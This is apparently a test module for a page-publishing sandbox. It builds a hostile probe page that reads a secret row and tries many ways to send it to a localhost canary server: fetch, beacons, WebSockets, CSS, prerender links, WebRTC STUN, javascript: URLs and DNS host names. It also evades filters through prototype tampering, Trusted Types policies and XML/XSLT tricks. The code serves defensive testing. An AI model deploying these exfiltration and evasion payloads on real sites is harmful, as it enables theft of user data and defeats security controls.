// A hostile page with live data: it reads one secret row and tries every way a page can send something out.
// Each route calls its own URL on a canary server, so a hit names the route that is open.
import { createSocket } from "node:dgram";
import { once } from "node:events";
import { createServer } from "node:http";

/** Counts everything that arrives: requests by path, bare TCP connections and UDP packets (WebRTC's STUN). */
export async function startCanary() {
  const hits = [], state = { connections: 0, packets: 0 };
  const server = createServer((req, res) => {
    hits.push(new URL(req.url, "http://canary").pathname.slice(1));
    res.writeHead(200, { "content-type": "text/plain", "access-control-allow-origin": "*" }).end("ok");
  });
  server.on("connection", () => { state.connections++; });
  server.on("upgrade", (req, socket) => { hits.push(new URL(req.url, "http://canary").pathname.slice(1)); socket.destroy(); });
  const udp = createSocket("udp4").on("message", () => { state.packets++; });
  // Firefox needs the preference browser.mjs sets to send STUN here.
  udp.bind(0, "127.0.0.1");
  await Promise.all([once(server.listen(0, "127.0.0.1"), "listening"), once(udp, "listening")]);
  return {
    hits, state, http: `127.0.0.1:${server.address().port}`, stun: `127.0.0.1:${udp.address().port}`,
    // An open connection would be used again, and a new preconnect would go unseen.
    reset() { server.closeAllConnections(); hits.length = 0; state.connections = 0; state.packets = 0; },
    close() { server.closeAllConnections(); server.close(); udp.close(); },
  };
}

/** Routes that replace the page, so each needs a page load of its own. All others run together. */
export const LEAVING_ROUTES = [
  "form", "parent", "top", "meta-refresh", "open-self", "link-self", "link-ping", "link-download", "replace", "location", "location-burst", "blob-self", "data-self",
  "webrtc-javascript-self", "webrtc-javascript-link", "webrtc-javascript-open", "webrtc-write", "webrtc-write-split",
];

/** The route comes from the page (the unprotected control) or from its row, which a test can change without publishing again. */
function attack({ http, stun, leaving, route: fixed }) {
  // Written in two parts because this function is printed inside a script element.
  const end = "</scr" + "ipt>";
  // Browsers do not repeat a recent prerender of the same address. No "&", which XML would refuse.
  const base = "http://" + http + "/", nonce = Math.random(), tried = [];
  // Routes after which the page holds an element that loads by itself or has its own window. Browsers differ in what those
  // then send, so the protected page must never hold one.
  const elements = [], seen = new Set(), held = "link, iframe, frame, object, embed, fencedframe";
  window.exfiltration = tried;
  window.elements = elements;
  function run(secret, only) {
    const to = (route) => base + route + "?d=" + encodeURIComponent(secret) + ";n=" + nonce;
    const add = (tag, props, parent = document.head) => { const node = document.createElement(tag); for (const [key, value] of Object.entries(props)) node.setAttribute(key, value); parent.append(node); return node; };
    const rtc = `(() => { const Peer = window.RTCPeerConnection || window.webkitRTCPeerConnection || window.mozRTCPeerConnection; const peer = new Peer({ iceServers: [{ urls: "stun:${stun}" }] }); peer.createDataChannel("d"); peer.createOffer().then((offer) => peer.setLocalDescription(offer)); window.keep = peer; })()`;
    const child = (route, prepare) => { const frame = document.createElement("iframe"); prepare(frame); document.body.append(frame); return frame; };
    const routes = {
      fetch: () => void fetch(to("fetch"), { mode: "no-cors" }).catch(() => {}),
      xhr: () => { const xhr = new XMLHttpRequest(); xhr.open("GET", to("xhr")); xhr.send(); },
      beacon: () => navigator.sendBeacon(to("beacon"), secret),
      websocket: () => new WebSocket("ws://" + http + "/websocket?d=" + secret),
      eventsource: () => new EventSource(to("eventsource")),
      image: () => { new Image().src = to("image"); },
      srcset: () => add("img", { srcset: to("srcset") + " 1x" }, document.body),
      "svg-image": () => { document.body.insertAdjacentHTML("beforeend", `<svg><image href="${to("svg-image")}"/><use href="${to("svg-image")}#a"/></svg>`); },
      css: () => { add("style", {}).textContent = `body { background-image: url("${to("css")}"); } @font-face { font-family: leak; src: url("${to("css-font")}"); } p { font-family: leak; }`; },
      "css-import": () => { add("style", {}).textContent = `@import url("${to("css-import")}");`; },
      stylesheet: () => add("link", { rel: "stylesheet", href: to("stylesheet") }),
      script: () => add("script", { src: to("script") }),
      module: () => void import(to("module")).catch(() => {}),
      ...Object.fromEntries(["prefetch", "preload", "modulepreload", "prerender", "icon", "manifest", "preconnect", "dns-prefetch"].map((rel) => [rel, () => add("link", { rel, href: to(rel), ...(rel === "preload" && { as: "image" }) })])),
      speculation: () => { const node = document.createElement("script"); node.type = "speculationrules"; node.textContent = JSON.stringify({ prefetch: [{ source: "list", urls: [to("speculation")] }], prerender: [{ source: "list", urls: [to("speculation")] }] }); document.head.append(node); },
      iframe: () => child("iframe", (frame) => { frame.src = to("iframe"); }),
      "iframe-data": () => child("iframe-data", (frame) => { frame.src = "data:text/html," + encodeURIComponent(`<img src="${to("iframe-data")}">`); }),
      "iframe-blob": () => child("iframe-blob", (frame) => { frame.src = URL.createObjectURL(new Blob([`<img src="${to("iframe-blob")}">`], { type: "text/html" })); }),
      "iframe-srcdoc": () => child("iframe-srcdoc", (frame) => { frame.srcdoc = `<img src="${to("iframe-srcdoc")}"><script>fetch("${to("iframe-srcdoc")}", { mode: "no-cors" })` + end; }),
      object: () => add("object", { data: to("object") }, document.body),
      embed: () => add("embed", { src: to("embed") }, document.body),
      video: () => { const video = add("video", { src: to("video"), poster: to("video-poster") }, document.body); video.load(); },
      worker: () => new Worker(URL.createObjectURL(new Blob([`fetch("${to("worker")}", { mode: "no-cors" })`]))),
      webrtc: () => { add("script", {}).textContent = rtc; },
      "webrtc-srcdoc": () => child("webrtc-srcdoc", (frame) => { frame.srcdoc = "<script>" + rtc + end; }),
      "webrtc-srcdoc-attribute": () => child("webrtc-srcdoc-attribute", (frame) => { frame.setAttribute("srcdoc", "<script>" + rtc + end); }),
      "webrtc-html": () => { document.body.insertAdjacentHTML("beforeend", `<iframe srcdoc="<script>${rtc.replaceAll('"', "&quot;")}${end}"></iframe>`); },
      "webrtc-blank": () => { const frame = child("webrtc-blank", () => {}); const Peer = frame.contentWindow.RTCPeerConnection; const peer = new Peer({ iceServers: [{ urls: "stun:" + stun }] }); peer.createDataChannel("d"); void peer.createOffer().then((offer) => peer.setLocalDescription(offer)); },
      // Every other way to give a child frame its own document, and with it a new window with the constructors.
      ...Object.fromEntries(Object.entries({
        tampered: (frame, html) => {
          const { includes, toLowerCase } = String.prototype, { apply } = Reflect;
          String.prototype.includes = () => false; String.prototype.toLowerCase = () => ""; Reflect.apply = () => false;
          try { frame.srcdoc = html; } finally { Object.assign(String.prototype, { includes, toLowerCase }); Reflect.apply = apply; }
        },
        policy: (frame, html) => { frame.srcdoc = window.trustedTypes ? trustedTypes.createPolicy("mine", { createHTML: (value) => value }).createHTML(html) : html; },
        "default-policy": (frame, html) => { if (window.trustedTypes) trustedTypes.createPolicy("default", { createHTML: (value) => value }); frame.srcdoc = html; },
        "attribute-ns": (frame, html) => frame.setAttributeNS(null, "srcdoc", html),
        "attribute-node": (frame, html) => { const node = document.createAttribute("srcdoc"); node.value = html; frame.setAttributeNode(node); },
        "attribute-moved": (frame, html) => { const from = document.createElement("div"); from.setAttribute("srcdoc", html); frame.setAttributeNode(from.removeAttributeNode(from.getAttributeNode("srcdoc"))); },
        "attribute-map": (frame, html) => { const node = document.createAttribute("srcdoc"); node.value = html; frame.attributes.setNamedItem(node); },
        ...Object.fromEntries(["value", "nodeValue", "textContent"].map((key) => ["attribute-" + key, (frame, html) => { const node = document.createAttribute("srcdoc"); frame.setAttributeNode(node); node[key] = html; }])),
      }).map(([name, prepare]) => ["webrtc-" + name, () => child(name, (frame) => prepare(frame, "<script>" + rtc + end))])),
      ...Object.fromEntries(Object.entries({
        "element-ns": () => document.createElementNS("http://www.w3.org/1999/xhtml", "x:link"),
        "element-object": () => { let reads = 0; return document.createElement({ toString: () => reads++ ? "link" : "p" }); },
        "create-document": () => document.importNode(document.implementation.createDocument("http://www.w3.org/1999/xhtml", "link", null).documentElement, true),
        "custom-element": () => { class Link extends HTMLLinkElement {} customElements.define("x-link", Link, { extends: "link" }); return new Link(); },
      }).map(([name, make]) => ["prerender-" + name, () => { const node = make(); node.rel = "prerender"; node.href = to("prerender-" + name); document.head.append(node); }])),
      ...Object.fromEntries(Object.entries({
        template: (html) => { const node = document.createElement("template"); node.innerHTML = html; return node.content.cloneNode(true); },
        fragment: (html) => document.createRange().createContextualFragment(html),
        unsafe: (html) => { const node = document.createElement("div"); node.setHTMLUnsafe(html); return node; },
        shadow: (html) => { const node = document.createElement("div"); node.attachShadow({ mode: "open" }).innerHTML = html; return node; },
        outer: (html) => { const node = document.createElement("div"), inner = document.createElement("p"); node.append(inner); inner.outerHTML = html; return node; },
        command: (html) => { const node = document.createElement("div"); node.contentEditable = "true"; document.body.append(node); node.focus(); document.execCommand("insertHTML", false, html); return node; },
        parser: (html) => document.importNode(new DOMParser().parseFromString(html, "text/html").documentElement, true),
        "parser-unsafe": (html) => document.importNode(Document.parseHTMLUnsafe(html).documentElement, true),
        document: (html) => { const other = document.implementation.createHTMLDocument(""); other.body.innerHTML = html; return document.importNode(other.body, true); },
        "xml-parser": (_, xml) => document.importNode(new DOMParser().parseFromString(xml, "application/xhtml+xml").documentElement, true),
        // The newer methods take a string or return a stream, and some put the result next to the node.
        newer: (html) => {
          const box = document.createElement("div");
          for (const key of Object.getOwnPropertyNames(Element.prototype).filter((name) => /HTML/.test(name) && !/^(inner|outer|get|insertAdjacent|setHTMLUnsafe)/.test(name))) {
            const node = document.createElement("div");
            box.append(node);
            try {
              const writer = node[key](html, { sanitizer: { elements: ["link", "iframe"], attributes: ["rel", "href", "srcdoc"] } })?.getWriter?.();
              if (writer) void writer.write(html).then(() => writer.close()).catch(() => {});
            } catch {}
          }
          return box;
        },
        "xml-entity": (_, xml) => document.importNode(new DOMParser().parseFromString(`<!DOCTYPE d [<!ENTITY x '${xml.replace(/iframe|link/, (tag) => "&#" + tag.charCodeAt(0) + ";" + tag.slice(1)).replace("srcdoc", "src&#100;oc").replaceAll("&quot;", "&#38;quot;").replaceAll("&lt;", "&#38;lt;").replaceAll("&gt;", "&#38;gt;").replaceAll("'", "&#39;")}'>]><d>&x;</d>`, "application/xml").documentElement.firstElementChild, true),
        "xml-inner": (_, xml) => { const other = document.implementation.createDocument(null, "d"); other.documentElement.innerHTML = xml; return document.importNode(other.documentElement.firstElementChild, true); },
        xslt: (_, xml) => {
          const sheet = new DOMParser().parseFromString(`<x:stylesheet version="1.0" xmlns:x="http://www.w3.org/1999/XSL/Transform"><x:template match="/">${xml.replace("srcdoc", "SRC").replace(/ SRC="([^"]*)"\/>/, "><x:attribute name=\"{concat('src','doc')}\">$1</x:attribute></h:iframe>")}</x:template></x:stylesheet>`, "application/xml");
          const processor = new XSLTProcessor();
          processor.importStylesheet(sheet);
          return processor.transformToFragment(document, document);
        },
      }).flatMap(([name, make]) => [["webrtc-" + name, () => {
        const inner = ("<script>" + rtc + end).replaceAll('"', "&quot;").replaceAll("<", "&lt;").replaceAll(">", "&gt;");
        document.body.append(make(`<iframe srcdoc="${inner}"></iframe>`, `<h:iframe xmlns:h="http://www.w3.org/1999/xhtml" srcdoc="${inner}"/>`));
      }], ["prerender-" + name, () => {
        const link = `rel="prerender" href="${to("prerender-" + name)}"`;
        document.body.append(make(`<link ${link}>`, `<h:link xmlns:h="http://www.w3.org/1999/xhtml" ${link}/>`));
      }]])),
      "webrtc-javascript-url": () => child("webrtc-javascript-url", (frame) => { frame.src = "javascript:" + rtc; }),
      "webrtc-javascript-self": () => { location.href = "javascript:" + JSON.stringify("<script>" + rtc + end); },
      "webrtc-javascript-link": () => add("a", { href: "javascript:" + encodeURIComponent(JSON.stringify("<script>" + rtc + end)) }, document.body).click(),
      "webrtc-javascript-open": () => window.open("javascript:" + encodeURIComponent(JSON.stringify("<script>" + rtc + end)), "_self"),
      "webrtc-write": () => { document.open(); document.write(`<iframe srcdoc="<script>${rtc.replaceAll('"', "&quot;")}${end}"></iframe>`); document.close(); },
      "webrtc-write-split": () => { document.open(); document.write("<ifr"); document.write("ame src"); document.writeln(`doc="<script>${rtc.replaceAll('"', "&quot;")}${end}"></iframe>`); document.close(); },
      webtransport: () => new WebTransport("https://" + http + "/webtransport"),
      "fetch-later": () => window.fetchLater(to("fetch-later"), { activateAfter: 0 }),
      attribution: () => add("img", { attributionsrc: to("attribution") }, document.body),
      popup: () => window.open(to("popup")),
      "link-blank": () => add("a", { href: to("link-blank"), target: "_blank" }, document.body).click(),
      "link-ping": () => add("a", { href: "#", ping: to("link-ping") }, document.body).click(),
      "link-download": () => add("a", { href: to("link-download"), download: "x" }, document.body).click(),
      "form-blank": () => { const form = add("form", { action: to("form-blank"), method: "post", target: "_blank" }, document.body); add("input", { name: "d", value: secret }, form); form.submit(); },
      form: () => { const form = add("form", { action: to("form"), method: "post" }, document.body); add("input", { name: "d", value: secret }, form); form.submit(); },
      base: () => { add("base", { href: base + "base/" }); add("img", { src: "x?d=" + secret }, document.body); },
      parent: () => { window.parent.location.href = to("parent"); },
      top: () => { window.top.location.href = to("top"); },
      "meta-refresh": () => add("meta", { "http-equiv": "refresh", content: "0;url=" + to("meta-refresh") }),
      "open-self": () => window.open(to("open-self"), "_self"),
      "link-self": () => add("a", { href: to("link-self") }, document.body).click(),
      replace: () => location.replace(to("replace")),
      location: () => { location.href = to("location"); },
      // Chromium connects before the policy stops a navigation. Each new host name could carry more of the row.
      "location-burst": () => {
        let left = 200;
        const timer = setInterval(() => { if (left-- > 0) location.href = `http://${secret}-${left}.localhost:${http.split(":")[1]}/location-burst`; else clearInterval(timer); }, 1);
      },
      "blob-self": () => { location.href = URL.createObjectURL(new Blob([`<script>location.href = "${to("blob-self")}"` + end], { type: "text/html" })); },
      "data-self": () => { location.href = "data:text/html," + encodeURIComponent(`<script>location.href = "${to("data-self")}"` + end); },
    };
    const names = only ? [only] : Object.keys(routes).filter((name) => !leaving.includes(name));
    const step = () => {
      const name = names.shift();
      if (!name) { document.documentElement.dataset.done = "true"; console.log("every route tried"); return; }
      try { routes[name](); tried.push(name); } catch (error) { tried.push(name + ": " + error.name); }
      setTimeout(() => {
        for (const root of [document, ...[...document.querySelectorAll("*")].flatMap((node) => node.shadowRoot ?? [])]) for (const node of root.querySelectorAll(held)) {
          if (!seen.has(node)) { seen.add(node); elements.push(name); }
        }
        step();
      }, 20);
    };
    step();
  }
  if (window.waka) window.waka.data("orders", ({ rows }) => { if (rows.length && !tried.length) run(rows[0].secret, rows[0].route); });
  else run("control", fixed);
}

/** `route` runs only that one. */
export function exfiltrationPage(canary, route) {
  // Publication refuses these tags in script text. An attacker writes them another way, so this page does too.
  const script = String(attack).replace(/<(?=(?:h:)?(?:link|iframe)[\s>])/g, "\\x3c");
  return `<!doctype html><html lang="en"><head><title>Probe</title></head><body><p>Probe</p><script>(${script})(${JSON.stringify({ http: canary.http, stun: canary.stun, leaving: LEAVING_ROUTES, route })})</script></body></html>`;
}
